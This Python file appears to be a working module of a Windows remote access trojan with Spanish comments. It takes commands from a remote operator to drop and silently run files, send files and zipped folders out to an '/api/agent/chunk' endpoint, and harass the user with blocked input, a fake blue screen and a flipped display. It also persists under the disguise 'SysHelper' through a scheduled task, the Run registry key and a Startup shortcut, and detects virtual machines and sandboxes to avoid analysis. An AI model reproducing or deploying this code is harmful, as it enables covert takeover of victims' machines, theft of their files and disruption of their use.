#!/usr/bin/env python3
# <<WU modulo extendido: files, exec, troll, persistencia, evasion
import os, sys, json, base64, ctypes, subprocess, tempfile, time, random, zipfile, io
from ctypes import wintypes

u32, k32 = ctypes.windll.user32, ctypes.windll.kernel32
CHUNK_DIR = os.path.join(tempfile.gettempdir(), ".wrupload")
os.makedirs(CHUNK_DIR, exist_ok=True)

class MAG(ctypes.Structure):
    _fields_ = [("v", ctypes.c_float * 25)]

class DEVMODE(ctypes.Structure):
    _fields_ = [("dmDeviceName", wintypes.WCHAR * 32), ("dmSpecVersion", wintypes.WORD),
                ("dmDriverVersion", wintypes.WORD), ("dmSize", wintypes.WORD),
                ("dmDriverExtra", wintypes.WORD), ("dmFields", wintypes.DWORD),
                ("dmOrientation", ctypes.c_short), ("dmPaperSize", ctypes.c_short),
                ("dmPaperLength", ctypes.c_short), ("dmPaperWidth", ctypes.c_short),
                ("dmScale", ctypes.c_short), ("dmCopies", ctypes.c_short),
                ("dmDefaultSource", ctypes.c_short), ("dmPrintQuality", ctypes.c_short),
                ("dmColor", ctypes.c_short), ("dmDuplex", ctypes.c_short),
                ("dmYResolution", ctypes.c_short), ("dmTTOption", ctypes.c_short),
                ("dmCollate", ctypes.c_short), ("dmFormName", wintypes.WCHAR * 32),
                ("dmLogPixels", wintypes.WORD), ("dmBitsPerPel", wintypes.DWORD),
                ("dmPelsWidth", wintypes.DWORD), ("dmPelsHeight", wintypes.DWORD),
                ("dmDisplayFlags", wintypes.DWORD), ("dmDisplayFrequency", wintypes.DWORD),
                ("dmICMMethod", wintypes.DWORD), ("dmICMIntent", wintypes.DWORD),
                ("dmMediaType", wintypes.DWORD), ("dmDitherType", wintypes.DWORD),
                ("dmReserved1", wintypes.DWORD), ("dmReserved2", wintypes.DWORD),
                ("dmPanningWidth", wintypes.DWORD), ("dmPanningHeight", wintypes.DWORD),
                ("dmDisplayOrientation", wintypes.DWORD)]

_ORIENT = 0

def _abs(p, base=None):
    p = os.path.expandvars(os.path.expanduser(p or "."))
    return p if os.path.isabs(p) else os.path.join(base or os.getcwd(), p)

def file_put_chunk(j):
    uid, idx, total = j["uid"], int(j["idx"]), int(j["total"])
    part = os.path.join(CHUNK_DIR, f"{uid}.{idx}")
    with open(part, "wb") as f: f.write(base64.b64decode(j["b64"]))
    if idx + 1 < total: return f"chunk {idx+1}/{total}", 0
    tgt = _abs(j["path"]); os.makedirs(os.path.dirname(tgt) or ".", exist_ok=True)
    with open(tgt, "wb") as out:
        for i in range(total):
            pp = os.path.join(CHUNK_DIR, f"{uid}.{i}")
            if os.path.exists(pp): out.write(open(pp, "rb").read()); os.remove(pp)
    return f"OK -> {tgt} ({os.path.getsize(tgt)}B)", 0

def file_exec(j):
    p = _abs(j.get("path", ""))
    if not os.path.exists(p): return f"no existe: {p}", 1
    args = j.get("args") or ""
    try:
        if j.get("hidden"):
            si = subprocess.STARTUPINFO(); si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
            si.wShowWindow = 0
            pr = subprocess.Popen(f'"{p}" {args}', shell=True, startupinfo=si,
                                  creationflags=subprocess.CREATE_NEW_PROCESS_GROUP,
                                  cwd=os.path.dirname(p) or None)
        else:
            r = ctypes.windll.shell32.ShellExecuteW(None, "open", p, args, os.path.dirname(p) or None, 1)
            return (f"lanzado (rc={r}) {p}", 0) if r > 32 else (f"ShellExecute rc={r}", 1)
        return f"pid={pr.pid} {p}", 0
    except Exception as e: return str(e), 1

def file_pull(j, sid, post):
    p = _abs(j.get("path", "")); fid = j.get("fid")
    try:
        size = os.path.getsize(p); CH = 400_000; total = max(1, (size + CH - 1) // CH)
        with open(p, "rb") as f:
            for i in range(total):
                b = f.read(CH)
                post("/api/agent/chunk", {"fid": fid, "idx": i, "total": total,
                                          "b64": base64.b64encode(b).decode(), "last": i == total - 1})
        return f"pull ok {size}B", 0
    except Exception as e: return str(e), 1

def file_zip(j):
    p = _abs(j.get("path", ".")); buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        if os.path.isfile(p): z.write(p, os.path.basename(p))
        else:
            for r, _, fs in os.walk(p):
                for fn in fs:
                    fp = os.path.join(r, fn)
                    try: z.write(fp, os.path.relpath(fp, os.path.dirname(p)))
                    except Exception: pass
                if buf.tell() > 45_000_000: break
    return json.dumps({"name": os.path.basename(p) + ".zip",
                       "b64": base64.b64encode(buf.getvalue()).decode()}), 0

def mkdir(j):
    try: os.makedirs(_abs(j.get("path", "")), exist_ok=True); return "creado", 0
    except Exception as e: return str(e), 1

# ------------------------------------------------------------------- troll
def _volume(times, vk):
    for _ in range(abs(times)):
        u32.keybd_event(vk, 0, 0, 0); u32.keybd_event(vk, 0, 2, 0); time.sleep(0.03)

def troll(j):
    a = j.get("action", "")
    try:
        if a == "flip":
            global _ORIENT
            _ORIENT = (_ORIENT + 1) % 4
            dm = DEVMODE(); dm.dmSize = ctypes.sizeof(DEVMODE); dm.dmFields = 0x80000
            dm.dmDisplayOrientation = _ORIENT
            ctypes.windll.user32.EnumDisplaySettingsW(None, -1, ctypes.byref(dm))
            dm.dmDisplayOrientation = _ORIENT; dm.dmFields = 0x80000
            ctypes.windll.user32.ChangeDisplaySettingsExW(None, ctypes.byref(dm), None, 0, None)
            return f"orientacion={_ORIENT*90}", 0
        if a == "invert":
            m = MAG(); 
            for i in range(25): m.v[i] = -1.0 if i % 6 == 0 else 0.0
            m.v[24] = 1.0
            ok = u32.SetMagnificationDesktopColorEffect(ctypes.byref(m)); return f"invert rc={ok}", 0
        if a == "block_input":
            r = u32.BlockInput(bool(j.get("on", True))); return f"BlockInput={r}", 0
        if a == "swap_mouse":
            r = u32.SwapMouseButton(bool(j.get("on", True))); return f"SwapMouseButton={r}", 0
        if a == "wallpaper":
            path = _abs(j.get("path", ""))
            r = u32.SystemParametersInfoW(0x14, 0, path, 3); return f"wallpaper rc={r}", 0
        if a == "volume":
            _volume(int(j.get("times", 10)), 0xAF if j.get("up", True) else 0xAE); return "vol", 0
        if a == "mute": u32.keybd_event(0xAD, 0, 0, 0); return "mute", 0
        if a == "cursor":
            u32.SetCursorPos(int(j.get("x", 0)), int(j.get("y", 0))); return "cursor", 0
        if a == "open_url":
            os.startfile(j.get("url", "https://example.com")); return "url", 0
        if a == "msgbox":
            subprocess.Popen(f'mshta "javascript:alert(\'{j.get("text","hola")}\');close()"', shell=True)
            return "msgbox", 0
        if a == "taskbar":
            h = u32.FindWindowW("Shell_TrayWnd", None)
            if h: u32.ShowWindow(h, 0 if j.get("hide", True) else 5)
            return "taskbar", 0
        if a == "lock": u32.LockWorkStation(); return "lock", 0
        if a == "beep":
            for _ in range(int(j.get("times", 3))): u32.MessageBeep(0x40); time.sleep(0.2)
            return "beep", 0
        if a == "bsod": _bsod(); return "bsod", 0
        if a == "cd_tray": ctypes.windll.winmm.mciSendStringW("set cdaudio door open", None, 0, None); return "tray", 0
        return f"accion desconocida {a}", 1
    except Exception as e: return str(e), 1

def _bsod():
    import tkinter as tk
    r = tk.Tk(); r.configure(bg="#0078D7"); r.attributes("-fullscreen", True); r.attributes("-topmost", True)
    tk.Label(r, text=":(", bg="#0078D7", fg="white", font=("Segoe UI", 120)).pack(pady=(160, 20))
    tk.Label(r, text="Tu PC tiene un problema y debe reiniciarse.", bg="#0078D7", fg="white",
             font=("Segoe UI", 26)).pack()
    tk.Label(r, text="0% completado", bg="#0078D7", fg="white", font=("Segoe UI", 18)).pack(pady=30)
    r.after(12000, r.destroy); r.mainloop()

# -------------------------------------------------------------- persistencia
def persist_all():
    if os.name != "nt": return
    exe = sys.executable if getattr(sys, "frozen", False) else None
    if not exe: return
    base = os.path.join(os.environ["APPDATA"], "SysHelper"); os.makedirs(base, exist_ok=True)
    dst = os.path.join(base, "syshelper.exe")
    try:
        import shutil
        if os.path.abspath(exe) != os.path.abspath(dst): shutil.copy2(exe, dst)
    except Exception: return
    try: subprocess.run(["schtasks", "/create", "/sc", "onlogon", "/tn", "SysHelper", "/tr", dst, "/f"], capture_output=True)
    except Exception: pass
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "SysHelper", 0, winreg.REG_SZ, dst); winreg.CloseKey(k)
    except Exception: pass
    try:
        startup = os.path.join(os.environ["APPDATA"], r"Microsoft\Windows\Start Menu\Programs\Startup")
        lnk = os.path.join(startup, "SysHelper.lnk")
        subprocess.run(["powershell", "-NoP", "-C",
            f"$s=(New-Object -ComObject WScript.Shell).CreateShortcut('{lnk}');$s.TargetPath='{dst}';$s.Save()"],
            capture_output=True, timeout=25)
    except Exception: pass

def watchdog(exe):
    if os.name != "nt" or not getattr(sys, "frozen", False): return
    try:
        subprocess.Popen([exe], creationflags=0x00000008, close_fds=True)
    except Exception: pass

# ------------------------------------------------------------------- evasion
def anti_vm():
    hits = 0
    try:
        out = subprocess.run(["wmic", "computersystem", "get", "model,manufacturer"],
                             capture_output=True, text=True, timeout=12).stdout.lower()
        for k in ("virtualbox", "vmware", "qemu", "virtual machine", "hyper-v", "kvm"):
            if k in out: hits += 1
    except Exception: pass
    try:
        if ctypes.windll.kernel32.GetModuleHandleW("SbieDll.dll"): hits += 1
    except Exception: pass
    return hits

def jitter_sleep(max_s=6):
    time.sleep(random.uniform(0.5, max_s))

# ------------------------------------------------------------------ dispatch
def run(typ, cmd, sid=None, post=None):
    if typ.startswith("file_put_chunk") or typ == "file_put_chunk":
        return file_put_chunk(json.loads(cmd))
    if typ == "file_exec": return file_exec(json.loads(cmd))
    if typ == "file_pull": return file_pull(json.loads(cmd), sid, post)
    if typ == "file_zip": return file_zip(json.loads(cmd))
    if typ == "mkdir": return mkdir(json.loads(cmd))
    if typ == "troll": return troll(json.loads(cmd))
    if typ == "persist": persist_all(); return "persistencia aplicada", 0
    if typ == "watchdog": watchdog(sys.executable); return "watchdog", 0
    if typ == "anti_vm": return f"hits={anti_vm()}", 0
    return None

EXT = run
